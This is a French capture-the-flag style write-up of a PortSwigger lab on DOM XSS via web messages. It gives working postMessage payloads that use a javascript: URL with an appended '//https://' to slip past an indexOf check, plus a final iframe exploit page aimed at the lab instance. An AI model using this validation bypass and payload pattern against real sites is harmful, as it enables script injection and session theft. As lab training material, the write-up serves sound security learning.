---
icon: code
---

# XSS DOM via Web Messages et URL JavaScript

### DOM XSS using web messages and a JavaScript URL

{% embed url="https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-a-javascript-url" %}

Laboratoire démontrant une vulnérabilité DOM provoquant une redirection/exécution via `postMessage`. L'objectif : construire une page HTML sur le serveur d'exploits qui envoie un message permettant d'exécuter `print()` dans la page cible.

```javascript
<script>
window.addEventListener('message', function(e) {
var url = e.data;
if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
    }
}, false);
</script>
```

La page cible écoute les messages postés et traite la donnée reçue comme une URL. Si la chaîne reçue contient `http:` ou `https:`, la page redirige (`location.href`) vers cette valeur. Le code côté cible est le suivant :

```javascript
window.postMessage('https://jord4n.pro', '*');
```

provoque bien une redirection sur `https://jord4n.pro`.

<figure><img src="../../.gitbook/assets/image (3077).png" alt=""><figcaption></figcaption></figure>

### Contournement de la validation

La validation ne bloque que les chaînes ne contenant pas `http:` ou `https:` (vérification via `indexOf`). On abuse donc de la logique `indexOf > -1` en ajoutant une portion `//https://...` après un schéma `javascript:` pour que la condition soit satisfaite tout en conservant un URL démarrant par `javascript:`. Par exemple :

```javascript
window.postMessage('javascript:alert(0)', '*'); 
```

* Pour ouvrir une alerte :

```javascript
window.postMessage('javascript:alert(0)//https://google.com', '*'); 
```

<figure><img src="../../.gitbook/assets/image (3078).png" alt=""><figcaption></figcaption></figure>

* Pour appeler `print()` :

```javascript
window.postMessage('javascript:print()//https://google.com', '*'); 
```

La partie `//https://google.com` sert uniquement à satisfaire la condition `indexOf('https:') > -1`.

<figure><img src="../../.gitbook/assets/image (3079).png" alt=""><figcaption></figcaption></figure>

#### Exploit final

La page d'attaque peut inclure un iframe vers la page vulnérable et, au chargement, poster le message malveillant vers le contenu embarqué. Exemple d’implémentation à placer sur le serveur d'exploitation :

{% code overflow="wrap" %}
```javascript
<iframe
  src="https://0a3c00e80375c1ca825c9cec00b50011.web-security-academy.net/"
  width="500"
  height="500"
 onload="this.contentWindow.postMessage('javascript:print()//https://google.com', '*'); "
</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3080).png" alt=""><figcaption></figcaption></figure>
